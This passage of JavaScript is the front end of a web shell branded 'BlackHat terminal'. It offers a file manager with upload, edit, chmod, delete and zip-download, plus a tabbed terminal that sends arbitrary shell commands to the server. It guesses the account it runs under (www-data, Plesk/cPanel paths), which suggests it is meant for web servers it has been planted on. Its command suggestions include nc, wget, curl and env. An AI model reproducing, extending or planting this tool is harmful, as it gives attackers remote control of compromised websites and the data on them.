    api('mkdir',{name:n}).then(function(){ toast('folder created: '+n); return fm.go(CWD,n); }).catch(fail); }); },
  ren:function(n){ bhPrompt('Rename "'+n+'" to:',n,function(t){ if(!t||t===n) return;
    api('rename',{from:n,to:t}).then(function(){ toast('renamed: '+n+' → '+t); return fm.go(CWD,t); }).catch(fail); }); },
  chm:function(n){ bhPrompt('chmod "'+n+'" (octal):','0644',function(m){ if(!m) return;
    api('chmod',{name:n,mode:m}).then(function(r){
      toast('chmod '+m+' on '+n); return fm.go(CWD,n); }).catch(fail); }); },

  rm:function(n){ bhConfirm('Delete "'+n+'" ?',function(yes){ if(!yes) return;
    api('rm',{name:absOf(n),rel:n}).then(function(r){
      if(r.deleted) toast('deleted: '+((r.gone&&r.gone.length)?r.gone.join(', '):n));
      else toast('not deleted: '+((r.missing&&r.missing.length)?r.missing.join(' | '):n),true);
      return fm.go(CWD);
    }).catch(fail); }); },

  mass:function(op){
    var names=selNames(); if(!names.length) return;
    var abs=names.map(absOf).join('\n');
    var label=names.length===1?names[0]:(names.length+' items');
    if(op==='rm'){ bhConfirm('Delete '+label+' ?',function(yes){ if(!yes) return;
      api('rm',{files:abs,rel:names.join('\n')}).then(function(r){
        if(r.deleted) toast('deleted: '+((r.gone&&r.gone.length)?r.gone.join(', '):r.deleted+' item(s)'));
        else toast('not deleted: '+((r.missing&&r.missing.length)?r.missing.join(' | '):'nothing'),true);
        return fm.go(CWD); }).catch(fail); }); return; }
    if(op==='chmod'){ bhPrompt('chmod all (octal):','0644',function(m){ if(!m) return;
      api('chmod',{files:abs,mode:m}).then(function(r){
        toast('chmod '+m+' on '+r.changed+' item(s)'); return fm.go(CWD); }).catch(fail); }); return; }
    bhPrompt((op==='copy'?'Copy':'Move')+' '+label+' to:',CWD,function(d){ if(!d) return;
      api(op,{files:abs,dst:d}).then(function(r){
        toast((op==='copy'?'copied ':'moved ')+(r.copied||r.moved)+' item(s)'); return fm.go(CWD); }).catch(fail); });
  },

  zipsel:function(){
    var names=selNames(); if(!names.length) return;
    toast('packing '+names.length+' item(s)…');
    var a=document.createElement('a');
    a.href=location.pathname+'?act=zipdl&path='+encodeURIComponent(CWD)+'&files='+encodeURIComponent(names.map(absOf).join('\n'));
    document.body.appendChild(a); a.click(); a.remove();
  },
  dl:function(n){ toast('downloading: '+n);
    var a=document.createElement('a');
    a.href=location.pathname+'?act=download&path='+encodeURIComponent(CWD)+'&file='+encodeURIComponent(absOf(n));
    a.download=n; document.body.appendChild(a); a.click(); a.remove(); },
  dlCur:function(){ if(ACT>=0&&TABS[ACT]) fm.dl(TABS[ACT].name); },

  save:function(){
    if(ACT<0||!TABS[ACT]) return;
    var t=TABS[ACT], val=$('edtx').value;
    $('edst').textContent='saving…';
    api('save',{file:t.file,data:val})
     .then(function(r){
       t.dirty=0; t.size=r.size;
       $('edst').textContent='saved '+sz(r.size);
       renderTabs(); toast('saved: '+t.name); stSave();
     }).catch(function(e){ $('edst').textContent='save failed'; fail(e); });
  }
};

var WRESTORE=null;
var ICO_MIN='<svg viewBox="0 0 20 20" width="14" height="14" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round"><path d="M5 13h10"/></svg>';
var ICO_UP='<svg viewBox="0 0 20 20" width="14" height="14" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round" stroke-linejoin="round"><path d="M10 15V5"/><path d="M5.5 9.5L10 5l4.5 4.5"/></svg>';
function setMinIcon(btnId, minimized){
  var b=$(btnId); if(!b) return;
  b.innerHTML=minimized?ICO_UP:ICO_MIN;
  b.title=minimized?'restore':'minimize';
}
function winSaveRect(w){
  var r=w.getBoundingClientRect();
  WRESTORE={left:r.left+'px',top:r.top+'px',width:r.width+'px',height:r.height+'px'};
}
function winApplyRestore(w){
  if(!WRESTORE){ w.style.left=''; w.style.top=''; w.style.right=''; w.style.bottom=''; w.style.width=''; w.style.height=''; w.style.transform=''; return; }
  w.style.left=WRESTORE.left; w.style.top=WRESTORE.top;
  w.style.width=WRESTORE.width; w.style.height=WRESTORE.height;
  w.style.right='auto'; w.style.bottom='auto'; w.style.transform='none';
}
function winOpen(){
  var w=$('win'); if(w.classList.contains('on')){ if(WMIN){ winMin(); } return; }
  w.className='on'; WMIN=0; WMAX=0;
  if(WRESTORE) winApplyRestore(w);
  else { w.style.left=''; w.style.top=''; w.style.right=''; w.style.bottom=''; }
}
function winMin(){
  var w=$('win');
  if(!WMIN){
    if(!WMAX) winSaveRect(w);
    WMIN=1; WMAX=0;
    w.classList.remove('max');
    w.classList.add('anim');
    w.style.left=''; w.style.top=''; w.style.right=''; w.style.bottom='';
    w.style.width=''; w.style.height=''; w.style.transform='';
    w.classList.add('min');
    setMinIcon('winMinBtn', true);
    setTimeout(function(){ w.classList.remove('anim'); },180);
  }else{
    WMIN=0;
    w.classList.add('anim');
    w.classList.remove('min');
    winApplyRestore(w);
    setMinIcon('winMinBtn', false);
    setTimeout(function(){ w.classList.remove('anim'); },180);
  }
}
function winMax(){
  var w=$('win');
  if(!WMAX){
    if(!WMIN) winSaveRect(w);
    WMAX=1; WMIN=0;
    w.classList.add('anim');
    w.classList.remove('min');
    w.classList.add('max');
    w.style.left='0'; w.style.top='0'; w.style.right='auto'; w.style.bottom='auto';
    w.style.width='100vw'; w.style.height='100vh'; w.style.transform='none';
    setMinIcon('winMinBtn', false);
    setTimeout(function(){ w.classList.remove('anim'); },180);
  }else{
    WMAX=0;
    w.classList.add('anim');
    w.classList.remove('max');
    winApplyRestore(w);
    setMinIcon('winMinBtn', false);
    setTimeout(function(){ w.classList.remove('anim'); },180);
  }
}
function winClose(){
  var dirty=TABS.filter(function(t){ return t.dirty; }).length;
  function doClose(){ TABS=[]; ACT=-1; $('win').className=''; renderTabs(); stSave(); }
  if(dirty) bhConfirm(dirty+' file(s) with unsaved changes. Close anyway?',function(y){ if(y) doClose(); });
  else doClose();
}
(function(){
  var bar=$('wbar'), w=$('win'), dx=0, dy=0, dragging=false;
  bar.addEventListener('mousedown',function(e){
    if(e.target.closest('.wtab')||e.target.closest('.wb')) return;
    if(WMAX||WMIN) return;
    dragging=true; bar.classList.add('drag');
    w.classList.remove('anim');
    var r=w.getBoundingClientRect(); dx=e.clientX-r.left; dy=e.clientY-r.top;
    w.style.transform='none';
    w.style.width=r.width+'px'; w.style.height=r.height+'px';
    w.style.left=r.left+'px'; w.style.top=r.top+'px';
    w.style.right='auto'; w.style.bottom='auto';
    function mv(ev){ if(!dragging) return;
      w.style.left=(ev.clientX-dx)+'px'; w.style.top=(ev.clientY-dy)+'px'; }
    function up(){ dragging=false; bar.classList.remove('drag');
      winSaveRect(w);
      document.removeEventListener('mousemove',mv); document.removeEventListener('mouseup',up); }
    document.addEventListener('mousemove',mv); document.addEventListener('mouseup',up);
    e.preventDefault();
  });
  bar.addEventListener('dblclick',function(e){ if(e.target.closest('.wtab')||e.target.closest('.wb')) return; winMax(); });
})();

function renderTabs(){
  var s=$('wtabstrip'); s.innerHTML='';
  TABS.forEach(function(t,i){
    var d=document.createElement('div');
    d.className='wtab'+(i===ACT?' act':'');
    d.innerHTML=tabIcon(t.name)+'<span>'+esc(t.name)+'</span>'+(t.dirty?'<span class="dot"></span>':'')+'<span class="tx">&#215;</span>';
    d.onclick=function(e){ if(e.button===1) return; tabGo(i); };
    d.onauxclick=function(e){ if(e.button===1){ e.preventDefault(); tabClose(i); } };
    d.onmousedown=function(e){ if(e.button===1) e.preventDefault(); };
    d.querySelector('.tx').onclick=function(e){ e.stopPropagation(); tabClose(i); };
    s.appendChild(d);
  });
  var a=s.querySelector('.wtab.act'); if(a&&a.scrollIntoView) a.scrollIntoView({block:'nearest',inline:'nearest'});
}
function stash(){ if(ACT<0||!TABS[ACT]) return;
  TABS[ACT].content=$('edtx').value; TABS[ACT].scroll=$('edtx').scrollTop; }
function tabGo(i){
  if(i<0||i>=TABS.length) return;
  stash(); ACT=i;
  var t=TABS[i];
  winOpen(); $('win').classList.remove('min'); WMIN=0;
  $('ednm').textContent=t.name;
  $('edsz').textContent=sz(t.size);
  $('edpm').textContent=t.perm;
  $('eddir').textContent=t.dir;
  $('edtx').value=t.content;
  $('edst').textContent=''; $('edpos').textContent='';
  paintLines(); renderTabs();
  $('edtx').scrollTop=t.scroll||0;
  stSave();
}
function tabClose(i){
  var t=TABS[i]; if(!t) return;
  stash();
  function doClose(){ TABS.splice(i,1);
    if(ACT>i) ACT--;
    if(!TABS.length){ ACT=-1; $('win').className=''; renderTabs(); stSave(); return; }
    if(ACT>=TABS.length) ACT=TABS.length-1;
    var k=ACT; ACT=-1; tabGo(k); }
  if(t.dirty) bhConfirm('Close "'+t.name+'" without saving?',function(y){ if(y) doClose(); });
  else doClose();
}
function openAbs(file){
  for(var i=0;i<TABS.length;i++) if(TABS[i].file===file){ tabGo(i); return; }
  api('read',{file:file}).then(function(r){
    TABS.push({file:r.file,name:r.name,dir:r.file.replace(/\/[^\/]*$/,''),
      content:r.binary?r.b64:r.text,binary:r.binary,size:r.size,perm:r.perm,mtime:r.mtime,dirty:0,scroll:0});
    renderTabs(); tabGo(TABS.length-1);
  }).catch(function(e){
    var m=(e&&e.message)?e.message:String(e);
    if(/permission/i.test(m)) toast('you dont have permission to open this file',true);
    else fail(e);
  });
}
function openFile(name){ openAbs(absOf(name)); }
function langOf(name){
  var e=extOf(name||'');
  if(['php','phtml','php5','php7','php8','inc'].indexOf(e)>=0) return 'php';
  if(['js','mjs','cjs','jsx','ts','tsx'].indexOf(e)>=0) return 'js';
  if(['css','scss','sass','less'].indexOf(e)>=0) return 'css';
  if(['html','htm','xhtml','vue','svelte','xml'].indexOf(e)>=0) return 'html';
  if(['py'].indexOf(e)>=0) return 'py';
  if(['json','jsonc'].indexOf(e)>=0) return 'json';
  if(['sh','bash','zsh','fish'].indexOf(e)>=0) return 'sh';
  if(['sql'].indexOf(e)>=0) return 'sql';
  return 'txt';
}
function hlEsc(s){ return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;'); }
function wrapTok(cls,s){ return '<span class="tok-'+cls+'">'+hlEsc(s)+'</span>'; }
function highlightCode(src,lang){
  if(!src) return '';
  /* token order: comments, strings, then keywords/numbers */
  var rules=[];
  if(lang==='php'||lang==='js'||lang==='py'||lang==='css'||lang==='sh'||lang==='sql'||lang==='html'){
    rules.push({re:/(\/\*[\s\S]*?\*\/|\/\/[^\n]*|#(?!\[)[^\n]*)/g, cls:'cm'});
  }
  if(lang==='html'||lang==='php'){
    rules.push({re:/(<!--[\s\S]*?-->)/g, cls:'cm'});
  }
  rules.push({re:/('(?:\\.|[^'\\])*'|"(?:\\.|[^"\\])*"|`(?:\\.|[^`\\])*`)/g, cls:'str'});
  rules.push({re:/\b(0x[0-9a-fA-F]+|\d+\.?\d*(?:e[+-]?\d+)?)\b/g, cls:'num'});
  var kws={
    php:'abstract|and|array|as|break|callable|case|catch|class|clone|const|continue|declare|default|die|do|echo|else|elseif|empty|enddeclare|endfor|endforeach|endif|endswitch|endwhile|eval|exit|extends|final|finally|fn|for|foreach|function|global|goto|if|implements|include|include_once|instanceof|insteadof|interface|isset|list|match|namespace|new|or|print|private|protected|public|require|require_once|return|static|switch|throw|trait|try|unset|use|var|while|xor|yield|true|false|null|self|parent',
    js:'async|await|break|case|catch|class|const|continue|debugger|default|delete|do|else|export|extends|finally|for|from|function|if|import|in|instanceof|let|new|of|return|static|super|switch|this|throw|try|typeof|var|void|while|with|yield|true|false|null|undefined',
    py:'and|as|assert|async|await|break|class|continue|def|del|elif|else|except|False|finally|for|from|global|if|import|in|is|lambda|None|nonlocal|not|or|pass|raise|return|True|try|while|with|yield',
    css:'important|from|to',
    sh:'if|then|else|elif|fi|for|while|do|done|case|esac|function|in|select|until|time|coproc',
    sql:'select|from|where|and|or|insert|into|values|update|set|delete|create|table|index|join|left|right|inner|outer|on|as|order|by|group|limit|offset|distinct|null|not|in|like|between|union|all|primary|key|foreign|references|drop|alter|add|column|default|true|false'
  };
  if(kws[lang]) rules.push({re:new RegExp('\\b('+kws[lang]+')\\b','gi'), cls:'kw'});
  if(lang==='php'||lang==='js') rules.push({re:/\b([A-Za-z_][\w]*)\s*(?=\()/g, cls:'fn'});
  if(lang==='php') rules.push({re:/(\$[A-Za-z_][\w]*)/g, cls:'var'});
  if(lang==='html'||lang==='php'){
    rules.push({re:/(&lt;\/?[A-Za-z][\w:-]*)/g, cls:'tag'});
    rules.push({re:/\b([\w:-]+)(?=\s*=)/g, cls:'attr'});
  }
  if(lang==='css'){
    rules.push({re:/([.#]?[A-Za-z_][\w-]*)(?=\s*\{)/g, cls:'fn'});
    rules.push({re:/([A-Za-z-]+)(?=\s*:)/g, cls:'attr'});
  }
  /* mark spans without overlapping by sequential replacement with placeholders */
  var marks=[];
  function put(m,cls){
    var id='\uE000'+marks.length+'\uE001';
    marks.push(wrapTok(cls,m));
    return id;
  }
  var out=src;
  /* work on raw text then escape remaining */
  rules.forEach(function(r){
    out=out.replace(r.re,function(m){ return put(m,r.cls); });
  });
  out=hlEsc(out);
  out=out.replace(/\uE000(\d+)\uE001/g,function(_,i){ return marks[+i]; });
  return out;
}
function paintHighlight(){
  var tx=$('edtx'), hl=$('edhl');
  if(!tx||!hl) return;
  var name=(ACT>=0&&TABS[ACT])?TABS[ACT].name:'';
  var lang=langOf(name);
  var val=tx.value;
  /* keep final newline so height matches */
  if(val.length && val[val.length-1]!=='\n') val+='\n';
  else if(!val) val=' ';
  hl.innerHTML=highlightCode(val,lang);
  hl.scrollTop=tx.scrollTop; hl.scrollLeft=tx.scrollLeft;
}
function paintLines(){
  var tx=$('edtx'), ln=$('edln');
  var n=tx.value.split('\n').length, s='';
  for(var i=1;i<=n;i++) s+=i+'\n';
  ln.textContent=s;
  paintHighlight();
}
$('edtx').addEventListener('input',function(){
  paintLines();
  if(ACT>=0&&TABS[ACT]&&!TABS[ACT].dirty){ TABS[ACT].dirty=1; renderTabs(); }
});
$('edtx').addEventListener('scroll',function(){
  $('edln').scrollTop=$('edtx').scrollTop;
  var hl=$('edhl'); if(hl){ hl.scrollTop=$('edtx').scrollTop; hl.scrollLeft=$('edtx').scrollLeft; }
});
$('edtx').addEventListener('click',function(){
  if(ACT<0) return;
  var up=this.value.slice(0,this.selectionStart).split('\n');
  $('edpos').textContent='ln '+up.length+', col '+(up[up.length-1].length+1);
});
$('edtx').addEventListener('keydown',function(e){
  if(e.key==='Tab'){ e.preventDefault();
    var t=$('edtx'), s=t.selectionStart, en=t.selectionEnd;
    t.value=t.value.slice(0,s)+'    '+t.value.slice(en); t.selectionStart=t.selectionEnd=s+4; paintLines();
    if(ACT>=0&&TABS[ACT]&&!TABS[ACT].dirty){ TABS[ACT].dirty=1; renderTabs(); } }
  if((e.ctrlKey||e.metaKey)&&e.key.toLowerCase()==='s'){ e.preventDefault(); fm.save(); }
  if((e.ctrlKey||e.metaKey)&&e.key.toLowerCase()==='w'){ e.preventDefault(); tabClose(ACT); }
});

['af_file','af_dir','af_del','af_chmod','af_cd','af_read'].forEach(function(id){
  var el=$(id); if(!el) return;
  el.addEventListener('keydown',function(e){
    if(e.key!=='Enter') return;
    if(id==='af_file') afMakeFile();
    else if(id==='af_dir') afMakeDir();
    else if(id==='af_del') afDelete();
    else if(id==='af_chmod') afChmod();
    else if(id==='af_cd') afCd();
    else if(id==='af_read') afRead();
  });
});

$('filter').addEventListener('input',function(){ FILTER=this.value; PAGE=0; var f2=$('filter2'); if(f2) f2.value=FILTER; render(); stSave(); });
(function(){
  var f2=$('filter2');
  if(f2) f2.addEventListener('input',function(){ FILTER=this.value; PAGE=0; var f=$('filter'); if(f) f.value=FILTER; render(); });
  var sk=$('sortKey'); if(sk) sk.onchange=function(){ SORT.k=this.value; PAGE=0; render(); };
  var sd=$('sortDir'); if(sd) sd.onchange=function(){ SORT.d=(this.value==='-1'?-1:1); PAGE=0; render(); };
  var sl=$('sortLimit'); if(sl){ sl.onchange=sl.oninput=function(){ LIMIT=Math.max(0,parseInt(this.value,10)||0); render(); }; }
})();


$('upf').addEventListener('change',function(){
  var files=Array.prototype.slice.call(this.files); if(!files.length) return;
  var un=$('af_upname'); if(un) un.textContent=files.length===1?files[0].name:(files.length+' files');
  var i=0, last=null, okCount=0, skipCount=0;
  (function next(){
    if(i>=files.length){
      if(okCount) toast('uploaded '+okCount+' file(s)'+(skipCount?(' · '+skipCount+' skipped'):''));
      else if(skipCount) toast(skipCount+' file(s) already exist', true);
      if(okCount) fm.go(CWD,last);
      return;
    }
    var cur=files[i];
    /* instant client check against current listing */
    if(DATA && DATA.items){
      for(var xi=0; xi<DATA.items.length; xi++){
        if(DATA.items[xi].n === cur.name){
          var kind = DATA.items[xi].t==='d' ? 'folder' : 'file';
          toast(kind+' already exists: '+cur.name, true);
          skipCount++; i++; next(); return;
        }
      }
    }
    toast('uploading: '+cur.name+' …');
    var reader=new FileReader();
    reader.onerror=function(){ toast('upload failed — cannot read file',true); i++; next(); };
    reader.onload=function(){
      var b64=String(reader.result||'');
      /* prefer base64 POST — works even when multipart uploads are blocked */
      var body=new URLSearchParams();
      body.set('act','upload');
      body.set('path',CWD);
      body.set('name',cur.name);
      body.set('data',b64);
      var url=(location.href.split('#')[0].split('?')[0])+'?act=upload&path='+encodeURIComponent(CWD);
      fetch(url,{
        method:'POST',
        headers:{'Content-Type':'application/x-www-form-urlencoded;charset=UTF-8'},
        body:body.toString(),
        credentials:'same-origin',
        cache:'no-store'
      })
      .then(function(r){ return r.text().then(function(t){ return {s:r.status,t:t}; }); })
      .then(function(x){
        var t=x.t, a=t.indexOf('{'), b=t.lastIndexOf('}');
        if(a<0||b<a) throw new Error('HTTP '+x.s+' not json: '+String(t).replace(/\s+/g,' ').slice(0,180));
        var r; try{ r=JSON.parse(t.slice(a,b+1)); }catch(e){ throw new Error('bad json: '+t.slice(a,a+160)); }
        if(r.ok===false) throw new Error(r.err||'error');
        last=r.name; okCount++; toast('uploaded: '+r.name+' ('+sz(r.size)+')');
        i++; next();
      })
      .catch(function(e){
        var msg=String(e.message||e);
        if(/already exists/i.test(msg)){ skipCount++; toast(msg,true); }
        else toast('upload failed — '+msg,true);
        i++; next();
      });
    };
    reader.readAsDataURL(cur);
  })();
  this.value='';
});

/* ============ TERMINAL (separate floating window + tabs) ============ */
var CMDS=['ls','ls -la','ls -lah','ll','cd','pwd','cat ','head ','tail ','rm ','rm -rf ','mkdir ','touch ','cp ','mv ','cat','head','tail','rm','rm -rf','mkdir','touch','cp','mv','whoami','id','uname -a','hostname','df -h','du -sh','free -h','ps aux','top','wget','curl','tar','tar -xzf','unzip','zip','chmod','chown','find','grep','echo','nano','vi','php -v','python3','perl','gcc','make','kill','killall','netstat -tulnp','ss -tulnp','ifconfig','ip a','crontab -l','env','export','history','clear','help','apt','apt-get','yum','systemctl','service','mount','ln -s','file','wc','sort','uniq','cut','awk','sed','stat','uptime','w','last','locate','updatedb','md5sum','base64','nc','ping','git'];
var TSESS=[], TACT=-1, TMIN=0, TMAX=0, TNEXT=1;
var TRESTORE=null; /* {left,top,width,height} before minimize/maximize */
function detectTermUser(){
  var u=(BH_INIT&&BH_INIT.user)?String(BH_INIT.user):'';
  var generic=/^(www-data|apache|nginx|nobody|http|httpd|daemon|root|n\/a)$/i;
  if(u && !generic.test(u)) return u;
  /* smart fallback from path / home (Plesk/cPanel style) */
  var paths=[(BH_INIT&&BH_INIT.home)||'',(BH_INIT&&BH_INIT.cwd)||'',CWD||''];
  for(var i=0;i<paths.length;i++){
    var p=String(paths[i]);
    var m=p.match(/\/(?:vhosts|home|clients)\/([^\/]+)/i);
    if(m&&m[1]&&!generic.test(m[1])) return m[1].replace(/\.(com|net|org|ch|de|io).*$/i,'');
    m=p.match(/\/home\/([^\/]+)/);
    if(m&&m[1]&&!generic.test(m[1])) return m[1];
  }
  return u||'user';
}
var TUSER=detectTermUser();

function termPromptText(cwd){
  /* show only the detected user, e.g. billiestagephp $ */
  return TUSER+' $';
}
function termActive(){ return (TACT>=0&&TSESS[TACT])?TSESS[TACT]:null; }
function termRenderTabs(){
  var s=$('ttabstrip'); if(!s) return; s.innerHTML='';
  TSESS.forEach(function(t,i){
    var d=document.createElement('div');
    d.className='ttab'+(i===TACT?' act':'');
    d.innerHTML='<span>'+esc(t.title)+'</span><span class="tx">&#215;</span>';
    d.onclick=function(e){ if(e.button===1) return; termGoTab(i); };
    d.onauxclick=function(e){ if(e.button===1){ e.preventDefault(); termCloseTab(i); } };
    d.onmousedown=function(e){ if(e.button===1) e.preventDefault(); };
    d.querySelector('.tx').onclick=function(e){ e.stopPropagation(); termCloseTab(i); };
    s.appendChild(d);
  });
}
function termStash(){
  var t=termActive(); if(!t) return;
  t.output=$('tout').innerHTML;
  t.input=$('termIn').value;
}
function termGoTab(i){
  if(i<0||i>=TSESS.length) return;
  termStash(); TACT=i;
  var t=TSESS[i];
  $('tout').innerHTML=t.output||'';
  $('tout').scrollTop=$('tout').scrollHeight;
  $('termIn').value=t.input||'';
  $('tpr').textContent=termPromptText(t.cwd);
  termRenderTabs();
  $('termIn').focus();
  paintGhost();
}
function termNewTab(cwd){
  termStash();
  var id=TNEXT++;
  var sess={id:id,title:'Terminal '+id,cwd:cwd||(BH_INIT&&BH_INIT.cwd)||CWD||'/',hist:[],histIdx:0,output:'',input:''};
  TSESS.push(sess); TACT=TSESS.length-1;
  $('tout').innerHTML='';
  $('termIn').value='';
  termOut('BlackHat terminal — '+TUSER+'\nType a command. TAB completes, ↑↓ history, Ctrl+T new tab.\n');
  $('tpr').textContent=termPromptText(sess.cwd);
  termRenderTabs();
  api('cmd',{cmd:'',tcwd:sess.cwd}).then(function(r){
    if(r.user){
      var g=/^(www-data|apache|nginx|nobody|http|httpd|daemon|n\/a)$/i;
      if(r.user && !g.test(r.user)) TUSER=r.user;
    }
    sess.cwd=r.cwd||sess.cwd;
    $('tpr').textContent=termPromptText(sess.cwd);
  }).catch(function(){});
  $('termIn').focus();
}
function termCloseTab(i){
  if(TSESS.length<=1){ termClose(); TSESS=[]; TACT=-1; return; }
  termStash();
  TSESS.splice(i,1);
  if(TACT>i) TACT--;
  if(TACT>=TSESS.length) TACT=TSESS.length-1;
  termGoTab(TACT);
}
function termSaveRect(w){
  var r=w.getBoundingClientRect();
  TRESTORE={left:r.left+'px',top:r.top+'px',width:r.width+'px',height:r.height+'px'};
}
function termApplyRestore(w){
  if(!TRESTORE) return;
  w.style.left=TRESTORE.left; w.style.top=TRESTORE.top;
  w.style.width=TRESTORE.width; w.style.height=TRESTORE.height;
  w.style.right='auto'; w.style.bottom='auto'; w.style.transform='none';
}
function termSyncIcon(){
  /* green only when terminal is open AND not minimized */
  var b=$('tmb'), t=$('termwin');
  if(!b) return;
  var active = t && t.classList.contains('on') && !TMIN;
  b.classList.toggle('on', !!active);
}
function termClose(){
  /* full close — used by the window X button */
  var t=$('termwin');
  termStash();
  t.className='';
  TMIN=0; TMAX=0;
  setMinIcon('termMinBtn', false);
  termSyncIcon();
  stSave();
}
function termToggle(){
  /* Windows-style taskbar: closed→open, open→minimize, minimized→restore */
  var t=$('termwin');
  if(!t) return;
  if(t.classList.contains('on')){
    if(TMIN){
      /* restore from minimized */
      termMin();
      termSyncIcon();
      $('termIn').focus();
    } else {
      /* visible → minimize (like clicking taskbar app) */
      termMin();
      termSyncIcon();
    }
    stSave();
    return;
  }
  /* closed → open */
  t.classList.remove('min','max','anim');
  t.className='on'; TMIN=0; TMAX=0;
  if(TRESTORE){ termApplyRestore(t); }
  else { t.style.left=''; t.style.top=''; t.style.right=''; t.style.bottom=''; t.style.transform=''; t.style.width=''; t.style.height=''; }
  setMinIcon('termMinBtn', false);
  termSyncIcon();
  if(!TSESS.length) termNewTab(CWD);
  else { termGoTab(TACT>=0?TACT:0); }
  $('termIn').focus();
  stSave();
}
function termMin(){
  var w=$('termwin');
  if(!TMIN){
    /* save current geometry, then dock to bottom of page */
    if(!TMAX) termSaveRect(w);
    TMIN=1; TMAX=0;
    w.classList.remove('max');
    w.classList.add('anim');
    /* clear inline position so CSS #termwin.min docks at bottom */
    w.style.left=''; w.style.top=''; w.style.right=''; w.style.bottom='';
    w.style.width=''; w.style.height=''; w.style.transform='';
    w.classList.add('min');
    setMinIcon('termMinBtn', true);
    termSyncIcon();
    stSave();
    setTimeout(function(){ w.classList.remove('anim'); },180);
  }else{
    /* restore to size/position before minimize */
    TMIN=0;
    w.classList.add('anim');
    w.classList.remove('min');
    termApplyRestore(w);
    setMinIcon('termMinBtn', false);
    termSyncIcon();
    stSave();
    setTimeout(function(){ w.classList.remove('anim'); },180);
  }
}
function termMax(){
  var w=$('termwin');
  if(!TMAX){
    if(!TMIN) termSaveRect(w);
    TMAX=1; TMIN=0;
    w.classList.add('anim');
    w.classList.remove('min');
    w.classList.add('max');
    w.style.left='0'; w.style.top='0'; w.style.right='auto'; w.style.bottom='auto';
    w.style.width='100vw'; w.style.height='100vh'; w.style.transform='none';
    setMinIcon('termMinBtn', false);
    termSyncIcon();
    setTimeout(function(){ w.classList.remove('anim'); },180);
  }else{
    TMAX=0;
    w.classList.add('anim');
    w.classList.remove('max');
    termApplyRestore(w);
    setMinIcon('termMinBtn', false);
    termSyncIcon();
    setTimeout(function(){ w.classList.remove('anim'); },180);
  }
}
function ansiToHtml(s){
  if(!s) return '';
  s=String(s).replace(/\033\[0m/g,'\x1b[0m');
  var out='', i=0, open=[];
  function closeAll(){ while(open.length){ out+='</span>'; open.pop(); } }
  while(i<s.length){
    if(s.charCodeAt(i)===27 && s[i+1]==='['){
      var j=i+2, codes='';
      while(j<s.length && /[0-9;]/.test(s[j])){ codes+=s[j]; j++; }
      if(j<s.length && (s[j]==='m'||s[j]==='H'||s[j]==='J'||s[j]==='K')){
        if(s[j]==='m'){
          var parts=codes===''?['0']:codes.split(';');
          for(var p=0;p<parts.length;p++){
            var n=parseInt(parts[p],10)||0;
            if(n===0) closeAll();
            else if(n===1){ out+='<span class="ansi-1">'; open.push(1); }
            else if((n>=30&&n<=37)||(n>=90&&n<=97)){ out+='<span class="ansi-'+n+'">'; open.push(n); }
          }
        }
        i=j+1; continue;
      }
    }
    var ch=s[i];
    if(ch==='&') out+='&amp;';
    else if(ch==='<') out+='&lt;';
    else if(ch==='>') out+='&gt;';
    else out+=ch;
    i++;
  }
  closeAll();
  return out;
}
function termOut(s,cls,asHtml){
  var o=$('tout');
  var d=document.createElement('div');
  if(cls) d.className=cls;
  if(asHtml) d.innerHTML=s;
  else if(s && /\x1b\[/.test(s)) d.innerHTML=ansiToHtml(s);
  else d.textContent=s;
  o.appendChild(d); o.scrollTop=o.scrollHeight;
  var t=termActive(); if(t) t.output=o.innerHTML;
}
function termOutLine(prompt, cmd){
  termOut('<span class="tp">'+esc(prompt)+'</span> <span class="tcmd">'+esc(cmd)+'</span>', '', true);
}
function termSuggest(v){
  if(!v) return '';
  var parts=v.split(/\s+/);
  if(parts.length<=1){
    var hits=[];
    for(var i=0;i<CMDS.length;i++)
      if(CMDS[i].indexOf(v)===0&&CMDS[i]!==v) hits.push(CMDS[i]);
    return hits[0]||'';
  }
  var last=parts[parts.length-1];
  var lastL=last.toLowerCase();
  if(!lastL) return '';
  var pool=[];
  if(DATA&&DATA.items){
    for(var j=0;j<DATA.items.length;j++) pool.push(DATA.items[j].n);
  }
  /* also suggest common paths */
  pool=pool.concat(['/home','/var','/tmp','/etc','/usr','/opt','../']);
  for(var k=0;k<pool.length;k++){
    var nm=pool[k];
    if(nm.toLowerCase().indexOf(lastL)===0 && nm.toLowerCase()!==lastL){
      parts[parts.length-1]=nm;
      return parts.join(' ');
    }
  }
  return '';
}
function paintGhost(){
  var v=$('termIn').value, s=termSuggest(v);
  var g=$('tghost');
  if(!s){ g.textContent=''; return; }
  var rest=s.slice(v.length);
  g.textContent='';
  var pre=document.createElement('span');
  pre.style.color='transparent'; pre.textContent=v;
  var rem=document.createElement('span'); rem.textContent=rest;
  g.appendChild(pre); g.appendChild(rem);
}
function trun(cmd){
  var sess=termActive(); if(!sess) return;
  termOutLine(termPromptText(sess.cwd), cmd);
  sess.hist.push(cmd); sess.histIdx=sess.hist.length;
  if(cmd==='clear'){ $('tout').innerHTML=''; sess.output=''; return; }
  if(cmd==='help'){
    termOut('TAB complete · ArrowRight accept · ↑↓ history · Ctrl+T new tab · Ctrl+L clear\ncd is tracked per tab');
    return;
  }
  api('cmd',{cmd:cmd,tcwd:sess.cwd}).then(function(r){
    if(r.user){
      var g=/^(www-data|apache|nginx|nobody|http|httpd|daemon|n\/a)$/i;
      if(r.user && !g.test(r.user)) TUSER=r.user;
    }
    if(r.out) termOut(r.out.replace(/\n$/,''), 'tout');
    sess.cwd=r.cwd||sess.cwd;
    $('tpr').textContent=termPromptText(sess.cwd);
    if(/^cd\b/.test(cmd)||/^(touch|mkdir|rm|mv|cp)\b/.test(cmd)){
      /* optionally sync file manager to this tab's cwd */
    }
  }).catch(function(e){ termOut(String(e.message||e),'te'); });
}
$('termIn').addEventListener('input',paintGhost);
$('termIn').addEventListener('keydown',function(e){
  var v=this.value, sess=termActive();
  if((e.ctrlKey||e.metaKey)&&e.key.toLowerCase()==='t'){ e.preventDefault(); termNewTab(); return; }
  if((e.ctrlKey||e.metaKey)&&e.key.toLowerCase()==='l'){ e.preventDefault(); $('tout').innerHTML=''; var sx=termActive(); if(sx) sx.output=''; return; }
  if(e.key==='Tab'){ e.preventDefault(); var s=termSuggest(v); if(s){ this.value=s; paintGhost(); } return; }
  if(e.key==='ArrowRight'&&this.selectionStart===v.length){
    var sg=termSuggest(v); if(sg){ this.value=sg; paintGhost(); e.preventDefault(); } return; }
